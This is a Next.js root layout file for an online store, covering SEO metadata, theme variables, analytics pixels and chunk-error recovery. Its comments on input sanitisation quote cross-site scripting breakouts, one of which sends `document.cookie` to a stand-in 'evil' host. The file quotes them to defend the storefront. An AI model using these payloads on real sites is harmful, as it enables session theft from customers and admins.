import CartDrawerProvider from "@/components/cart-drawer";
import SpinWheel from "@/components/spin-wheel";
import type { Metadata, Viewport } from "next";
import "./globals.css";
import RevealInit from "@/components/reveal";
import PageViewTracker from "@/components/pageview";
import PageTransition from "@/components/page-transition";
import ViewTransitionRoot from "@/components/view-transition-root";
import { ScrollToTop } from "@/components/chrome";
import { CartProvider } from "@/components/store";
import PushRegister from "@/components/push-register";
import PushNudge from "@/components/push-nudge";
import { getSettings, publicSettings } from "@/lib/settings";
import { variantKey } from "@/lib/variant-key";
import { clean } from "@/lib/search";
import { safeCssValue, safeCssFontStack, safeCssInteger, safeCssFontSize, safeCssLineHeight, safeGoogleTagId, safeNumericId, safeTikTokPixelId, safeAspectRatio } from "@/lib/sanitize";
import { seoKeywords } from "@/lib/seo";

export const viewport: Viewport = {
  width: "device-width",
  initialScale: 1,
  maximumScale: 5,
  viewportFit: "cover",
  themeColor: "#faf9f7",
};

/* Share images: use the 1200px variant instead of the full-res original */
const ogImage = (u?: string) => {
  const m = /^\/api\/media\/([a-z0-9]+)$/i.exec(u || "");
  return m ? `/api/media/${m[1]}/${variantKey(1200)}` : u;
};

export async function generateMetadata(): Promise<Metadata> {
  try {
    const s = publicSettings(await getSettings());
    const siteUrl = process.env.NEXT_PUBLIC_SITE_URL || process.env.VERCEL_URL || "";
    return {
      // without metadataBase every absolute share URL (og:image, canonical) silently
      // resolves to nothing — social previews then show no preview picture
      metadataBase: new URL(siteUrl ? (siteUrl.startsWith("http") ? siteUrl : "https://" + siteUrl) : "https://sinzooffcial.com"),
      title: {
        default: clean(s.seo?.metaTitle) || `${s.store?.name || "Store"} — ${clean(s.store?.tagline) || "Shop online, pay on delivery"}`,
        template: `%s · ${s.store?.name || "Store"}`,
      },
      description: clean(s.seo?.metaDescription) || clean(s.store?.tagline) || "",
      // brand spellings (sinzo/shinzo/sinjo) + garment keywords (pant, baggy, wide leg, jacket…)
      // so search engines associate those queries with the store — see lib/seo.ts
      keywords: seoKeywords([clean(s.store?.name || ""), clean(s.store?.tagline || "")]),
      // one canonical host: http/https/www variants otherwise all get indexed
      alternates: { canonical: "/" },
      robots: {
        index: true, follow: true,
        googleBot: { index: true, follow: true, "max-image-preview": "large", "max-snippet": -1 },
      },
      openGraph: {
        type: "website",
        siteName: s.store?.name || "Store",
        locale: "en_BD",
        url: (process.env.NEXT_PUBLIC_SITE_URL || "https://sinzooffcial.com").replace(/\/$/, "") + "/",
        title: clean(s.seo?.metaTitle) || s.store?.name,
        description: clean(s.seo?.metaDescription) || clean(s.store?.tagline) || "",
        images: s.homepage?.heroImage ? [ogImage(s.homepage.heroImage)] : [],
      },
    };
  } catch { return { title: "Store" }; }
}

export default async function RootLayout({ children }: { children: React.ReactNode }) {
  let cfg: any = null;
  try { cfg = publicSettings(await getSettings()); } catch {}
  const theme = cfg?.theme || {};
  const siteBase = (process.env.NEXT_PUBLIC_SITE_URL || "https://sinzooffcial.com").replace(/\/$/, "");
  const orgLd = cfg?.store?.name ? {
    "@context": "https://schema.org",
    "@graph": [
    {
      "@type": "Organization",
      "@id": siteBase + "/#organization",
      name: cfg.store.name,
      url: siteBase + "/",
      ...(cfg.store.logo ? { logo: cfg.store.logo } : {}),
      ...(cfg.store.email ? { email: cfg.store.email } : {}),
      ...(cfg.store.phone ? { telephone: cfg.store.phone } : {}),
      ...(cfg.store.address ? { address: { "@type": "PostalAddress", streetAddress: cfg.store.address } } : {}),
      sameAs: [cfg.store?.facebook, cfg.store?.instagram, cfg.store?.tiktok, cfg.store?.youtube].filter(Boolean),
    },
    {
      "@type": "WebSite",
      "@id": siteBase + "/#website",
      url: siteBase + "/",
      name: cfg.store.name,
      description: cfg.store?.tagline || undefined,
      publisher: { "@id": siteBase + "/#organization" },
      inLanguage: ["en", "bn"],
      potentialAction: {
        "@type": "SearchAction",
        target: { "@type": "EntryPoint", urlTemplate: siteBase + "/products?q={search_term_string}" },
        "query-input": "required name=search_term_string",
      },
    },
    ],
  } : null;
  /* Maintenance mode: block the storefront for non-admins (admins keep full access).
     The session cookie is only read when maintenance is actually ON. Reading cookies() on
     every render opts the whole storefront out of static generation — every page would be
     re-rendered per visitor, 3-4 DB round-trips each. */
  if (cfg?.maintenance?.enabled) {
    let adminBypass = false;
    try {
      const { getSessionUser } = await import("@/lib/auth");
      adminBypass = !!(await getSessionUser());
    } catch {}
    if (!adminBypass) {
    const store = cfg.store || {};
    return (
      <html lang="en" suppressHydrationWarning>
        <head>
          <script dangerouslySetInnerHTML={{ __html: `(function(){try{var m=localStorage.getItem("sz_theme")||"system";var d=m==="dark"||(m==="system"&&matchMedia("(prefers-color-scheme: dark)").matches);document.documentElement.setAttribute("data-theme",d?"dark":"light");}catch(e){document.documentElement.setAttribute("data-theme","light");}})();` }} />
          {/* Validated, not interpolated raw: theme.bg comes from Admin → Settings and lands
              inside a <style> element, where `red}</style><script>…` breaks out. */}
          <style dangerouslySetInnerHTML={{ __html: `:root{--bg:${safeCssValue(theme.bg, "#faf9f7")};--text:${safeCssValue(theme.text, "#141414")};}` }} />
        </head>
        <body>
          <div style={{ minHeight: "100vh", display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", textAlign: "center", padding: 24, background: "var(--bg)", color: "var(--text)" }}>
            <div className="logo" style={{ fontSize: 30, letterSpacing: "0.3em" }}>{store.name || "STORE"}</div>
            <h1 style={{ fontFamily: "var(--font-head)", fontSize: 32, margin: "30px 0 10px" }}>We&apos;re doing a little maintenance.</h1>
            <p style={{ color: "#6f6a63", maxWidth: 420 }}>{cfg.maintenance.message || "We'll be back soon."}</p>
            {store.facebook && <a href={store.facebook} style={{ marginTop: 18, borderBottom: "1px solid" }}>Follow us for updates</a>}
          </div>
        </body>
      </html>
      );
    }
  }
  /* Every value below is interpolated into a <style> element on EVERY page of the site.
     They all originate in Admin → Settings, so a value is not trusted just because an
     admin typed it: a MARKETING/ADMIN account that is phished or compromised could
     otherwise plant `red}</style><script>…` and get persistent script execution on the
     storefront for all customers and all other admins. Each setting is therefore
     re-validated against the shape it is supposed to have (colour, font stack, integer,
     ratio) and silently falls back to nothing when it does not match. See lib/sanitize.ts. */
  const bg = safeCssValue(theme.bg);
  const text = safeCssValue(theme.text);
  const accent = safeCssValue(theme.accent);
  const headingFont = safeCssFontStack(theme.headingFont);
  const bodyFont = safeCssFontStack(theme.bodyFont);
  const radius = safeCssInteger(theme.radius);
  const containerWidth = safeCssInteger(theme.containerWidth);
  const imgRatio = safeAspectRatio(theme.productImageRatio);
  /* Admin → Settings → "Description text size". One knob: every paragraph, list item and
     sub-heading inside the PDP description is sized in `em` off this variable, so spacing
     tightens together with the text instead of leaving big gaps behind. */
  const descSize = safeCssFontSize(theme.descriptionSize);
  /* Same idea for the line-to-line spacing: one unitless number, shared by paragraphs, list
     items and sub-headings inside the description. */
  const descLineHeight = safeCssLineHeight(theme.descriptionLineHeight);
  const cssVars = `
    :root {
      ${bg ? `--bg:${bg};` : ""}
      ${text ? `--text:${text};` : ""}
      ${accent ? `--accent:${accent};` : ""}
      ${headingFont ? `--font-head:${headingFont};` : ""}
      ${bodyFont ? `--font-body:${bodyFont};` : ""}
      ${radius ? `--radius:${radius}px;` : ""}
      --img-ratio:${imgRatio};
      ${descSize ? `--pdp-desc-size:${descSize}px;` : ""}
      ${descLineHeight ? `--pdp-desc-lh:${descLineHeight};` : ""}
      ${containerWidth ? `--container:${containerWidth}px;` : ""}
    }`;
  /* Google Tag Manager ids have a rigid shape (GTM-XXXXXXX). It was interpolated raw into
     an inline <script>, so `');fetch('//evil/'+document.cookie);//` closed the string and
     ran arbitrary code site-wide — from an account that only needs the "settings" perm. */
  const gtmId = safeGoogleTagId(cfg?.integrations?.gtmId);
  /* Meta Pixel id is numeric — anything else (e.g. `1');evil();//`) is dropped, so the
     server-rendered base snippet below can never be broken out of. */
  const pixelId = safeNumericId(cfg?.integrations?.metaPixelId);
  /* TikTok: same idea — the id is validated (letters/digits only) before it is placed
     inside a quoted JS string in the snippet below. */
  const tiktokPixelId = safeTikTokPixelId(cfg?.integrations?.tiktokPixelId);
  return (
    <html lang="en" suppressHydrationWarning>
      <head>
        <script dangerouslySetInnerHTML={{ __html: `(function(){try{var m=localStorage.getItem("sz_theme")||"system";var d=m==="dark"||(m==="system"&&matchMedia("(prefers-color-scheme: dark)").matches);document.documentElement.setAttribute("data-theme",d?"dark":"light");}catch(e){document.documentElement.setAttribute("data-theme","light");}})();` }} />
        <style dangerouslySetInnerHTML={{ __html: cssVars }} />
        <link rel="preload" href="/fonts/charm-400.woff2" as="font" type="font/woff2" crossOrigin="anonymous" />
        <link rel="manifest" href="/manifest.webmanifest" />
        {/* without an explicit 32px/ico entry browsers request /favicon.ico and got a 19 KB
            HTML 404 page back (that response is also uncacheable, so it repeats on every visit) */}
        <link rel="icon" href="/favicon.ico" sizes="48x48" />
        <link rel="icon" href="/icon-192.png" sizes="192x192" type="image/png" />
        <link rel="mask-icon" href="/icon-192.png" color="#141414" />
        <link rel="apple-touch-icon" href="/apple-touch-icon.png" />
        {/* No font preconnect or stylesheet on purpose: the theme heading/body fonts are a <select> of
            system stacks (Didot/Bodoni/Georgia plus the UI sans), so nothing is ever downloaded from
            Google. The old preconnect was a free DNS+TCP+TLS round trip on every view. If a real webfont
            is added later, put the preconnect and the stylesheet link back in together. */}
        {gtmId ? (
          <script id="gtm" dangerouslySetInnerHTML={{ __html: `(function(w,d,s,l,i){w[l]=w[l]||[];w[l].push({'gtm.start':new Date().getTime(),event:'gtm.js'});var f=d.getElementsByTagName(s)[0],j=d.createElement(s),dl=l!='dataLayer'?'&l='+l:'';j.async=true;j.src='https://www.googletagmanager.com/gtm.js?id='+i+dl;f.parentNode.insertBefore(j,f);})(window,document,'script','dataLayer','${gtmId}');` }} />
        ) : null}
        <script id="sz-cfg" type="application/json" dangerouslySetInnerHTML={{ __html: JSON.stringify(cfg || {}).replace(/</g, "\\u003c") }} />
        {orgLd ? (
          /* Entity + sitelinks-searchbox markup for the whole site (the PDP has Product
             schema, but "/" had no structured data at all → no knowledge panel, no
             sitelinks search box, and brand queries show a bare listing). */
          <script type="application/ld+json" dangerouslySetInnerHTML={{ __html: JSON.stringify(orgLd).replace(/</g, "\\u003c") }} />
        ) : null}
        {/* Meta Pixel BASE CODE, server-rendered into <head> of EVERY page (root layout):
            previously fbevents.js was only injected client-side by ensurePixel(), so the
            pixel was absent until JS ran and missed early events. The loader script gets
            id="meta-pixel" so the client-side ensurePixel() sees it and never double-inits.
            pixelId above is digits-only validated → safe to interpolate into the snippet. */}
        {/* fbevents.js (~277 KiB incl. config) is loaded AFTER window load so it never
            competes with LCP/main thread (PSI: long tasks + unused JS). The fbq queue stub
            is created immediately so early events queue up and flush on load; the deferred
            injector is guarded by the meta-pixel id so client ensurePixel() can't double-load. */}
        {/* Match identity that must exist BEFORE the first event, not after fbevents.js
            arrives. fbevents.js is deferred to after window load, so a ViewContent or
            AddToCart fired on mount used to reach Meta with no _fbp cookie and no
            stable external_id at all — Meta logged those as "missing user data
            parameters". Both values are Meta-documented shapes:
              _fbp → fb.1.<timestamp>.<random>   (Meta reuses an existing valid cookie)
              sz_uid → our own anonymous visitor id, used as external_id on both the
                       pixel and the server so guest events join one profile.
            No PII, first-party, 90/400 days, SameSite=Lax (+Secure on https). */}
        {pixelId ? (
          <script id="sz-match-boot" dangerouslySetInnerHTML={{ __html: `(function(){try{var ck=function(n){var m=document.cookie.match(new RegExp("(?:^|; )"+n+"=([^;]*)"));return m?decodeURIComponent(m[1]):""};var sec=location.protocol==="https:"?"; Secure":"";if(!/^fb\\.\\d\\.\\d{10,16}\\.\\d{1,32}$/.test(ck("_fbp"))){document.cookie="_fbp=fb.1."+Date.now()+"."+Math.floor(Math.random()*1e10)+"; path=/; max-age="+(60*60*24*90)+"; SameSite=Lax"+sec;}var u=ck("sz_uid");if(!/^[a-z0-9][a-z0-9._:-]{1,127}$/.test(u)){var r="",a=new Uint8Array(16);if(window.crypto&&crypto.getRandomValues){crypto.getRandomValues(a);for(var i=0;i<16;i++)r+=("0"+a[i].toString(16)).slice(-2);}else{for(var j=0;j<32;j++)r+=Math.floor(Math.random()*16).toString(16);}document.cookie="sz_uid=u_"+r+"; path=/; max-age="+(60*60*24*400)+"; SameSite=Lax"+sec;}}catch(e){}})();` }} />
        ) : null}
        {pixelId ? (
          <script id="meta-pixel-base" dangerouslySetInnerHTML={{ __html: `!function(f,b,e,v,n,t,s){if(f.fbq)return;n=f.fbq=function(){n.callMethod?n.callMethod.apply(n,arguments):n.queue.push(arguments)};if(!f._fbq)f._fbq=n;n.push=n;n.loaded=!0;n.version='2.0';n.queue=[];var load=function(){if(b.getElementById('meta-pixel'))return;t=b.createElement(e);t.id='meta-pixel';t.async=!0;t.src=v;s=b.getElementsByTagName(e)[0];s.parentNode.insertBefore(t,s)};if(b.readyState==='complete'){setTimeout(load,1200)}else{f.addEventListener('load',function(){setTimeout(load,1200)})}}(window,document,'script','https://connect.facebook.net/en_US/fbevents.js');fbq('init','${pixelId}',(function(){try{var m=document.cookie.match(/(?:^|; )sz_uid=([^;]*)/);var u=m?decodeURIComponent(m[1]):'';var o={country:'bd'};if(/^[a-z0-9][a-z0-9._:-]{1,127}$/.test(u))o.external_id=u;return o;}catch(e){return {country:'bd'};}})());window.__szMetaPixelInit=true;` }} />
        ) : null}
        {/* No-JS fallback: the pixel is loaded by JS, so a visitor with JavaScript
            disabled (or a crawler that runs none) was never counted at all. Meta's own
            snippet ships the same noscript image. */}
        {pixelId ? (
          <noscript dangerouslySetInnerHTML={{ __html: `<img height="1" width="1" style="display:none" alt="" src="https://www.facebook.com/tr?id=${encodeURIComponent(pixelId)}&ev=PageView&noscript=1" />` }} />
        ) : null}
        {/* TikTok Pixel BASE CODE — server-rendered so the SDK request starts with the page
            instead of after hydration. `ttq` is a queue: page()/track() calls made before the
            SDK arrives are replayed, which is what makes the very first PageView reliable.
            ttq.page() fires exactly one PageView per full page load; client-side route changes
            call it again from components/store.tsx. */}
        {tiktokPixelId ? (
          <script id="tiktok-pixel-base" dangerouslySetInnerHTML={{ __html: `(function(w,d,t){w.TiktokAnalyticsObject=t;var q=w[t]=w[t]||[];q.methods=["page","track","identify","instances","debug","on","off","once","ready","alias","group","enableCookie","disableCookie"];q.setAndDefer=function(o,n){o[n]=function(){o.push([n].concat(Array.prototype.slice.call(arguments,0)));};};for(var i=0;i<q.methods.length;i++)q.setAndDefer(q,q.methods[i]);q.load=function(id){var s=d.createElement("script");s.id="tiktok-pixel";s.async=true;s.src="https://analytics.tiktok.com/i18n/pixel/sdk.js?sdkid="+encodeURIComponent(id);d.head.appendChild(s);};q.load("${tiktokPixelId}");q.page();})(window,document,"ttq");` }} />
        ) : null}
      </head>
      <body>
        <script dangerouslySetInnerHTML={{ __html: `(function(){
  try{
    var K="sz_chunk_err", MAX=5, GAP=60000;
    /* A rebuilt bundle under an open tab is the one crash we cannot prevent: the page in memory
       asks for a module that no longer exists in the chunk it loads and webpack throws
       "Cannot read properties of undefined (reading 'call')". This used to be handled once per
       tab, so a tab that had already been healed once sat on a half-broken page (or the Oops
       card) afterwards. Now the reload budget is time-based: one reload per minute, at most five
       per tab — enough to walk out of any rebuild or deploy, never a reload loop. */
    var used=function(){try{return JSON.parse(sessionStorage.getItem(K)||"null")||{n:0,at:0};}catch(e){return {n:0,at:0};}};
    var heal=function(m){
      try{ fetch("/api/client-error",{method:"POST",headers:{"Content-Type":"application/json"},keepalive:true,
             body:JSON.stringify({message:m,url:location.pathname+location.search})}).catch(function(){}); }catch(e){}
      var s=used(), now=Date.now();
      if(s.n>=MAX||now-(s.at||0)<GAP) return;            /* budget spent — leave the page alone */
      try{ sessionStorage.setItem(K,JSON.stringify({n:s.n+1,at:now})); }catch(e){}
      setTimeout(function(){
        try{var u=new URL(location.href);
            if(!u.searchParams.has("_r")){u.searchParams.set("_r",String(Date.now()));location.replace(u.toString());return;}}catch(e){}
        location.reload();
      },50);
    };
    /* components/safe-section.tsx catches a section-level failure so the rest of the page can
       still render — but if that failure is the bundle itself, the section would just vanish.
       Expose the heal so a missing section can also walk the tab back to a consistent build. */
    window.__szHeal=heal;
    window.addEventListener("error",function(e){
      var s=e&&e.target&&e.target.src||"";
      if(s&&s.indexOf("/_next/")>-1){ heal("chunk load fail: "+s.split("/").pop()); return; }
      var m=String(e&&e.message||"");
      if(m.indexOf("reading 'call'")>-1) heal("stale bundle: "+m.slice(0,120)+" @ "+String(e&&e.filename||"").split("/").pop());
    },true);
    window.addEventListener("unhandledrejection",function(e){
      var m=String(e&&e.reason&&e.reason.message||e&&e.reason||"");
      if(m.indexOf("dynamically imported module")>-1||m.indexOf("Loading chunk")>-1||m.indexOf("ChunkLoadError")>-1) heal("chunk reject: "+m.slice(0,200));
    });
  }catch(e){}
})();` }} />
        <CartProvider>
        <CartDrawerProvider>
        {/* Reading-progress bar for the whole storefront. `animation-timeline: scroll(root)` in
            globals.css drives it — no JS scroll listener, and browsers without the feature never
            show it (display:none until @supports matches). The admin panel has its own layout and
            is excluded by `body:has(.admin-body)`. */}
        <div className="scroll-progress" aria-hidden />
        {children}
        <SpinWheel enabled={cfg?.spinWheel?.enabled === true} />
        <ScrollToTop />
        </CartDrawerProvider>
        </CartProvider>
        <PushRegister />
        <PushNudge />
        <RevealInit />
        <PageViewTracker />
        <PageTransition />
        <ViewTransitionRoot />
        {process.env.NODE_ENV === "development" && (
          /* Dev-preview self-heal. This sandbox restarts and takes the dev server with it, and a
             tab that is merely sitting there never hits the chunk-error reload above — it just keeps
             painting the last render forever (the "+" looks like the old "Add" pill, etc.). So poll
             quietly and reload ONCE on the down→up edge. Dev only: never emitted into the prod HTML,
             and the 15 s floor keeps a restart storm from reloading mid-typing. */
          <script dangerouslySetInnerHTML={{ __html: `(function(){var down=0,last=0;setInterval(function(){fetch(location.pathname,{method:"HEAD",cache:"no-store"}).then(function(r){if(down&&r.ok&&Date.now()-last>15000){last=Date.now();location.reload();}down=0;}).catch(function(){if(!down)down=Date.now();});},8000);})();` }} />
        )}
        <script dangerouslySetInnerHTML={{ __html: `history.scrollRestoration = 'manual';` }} />
      </body>
    </html>
  );
}
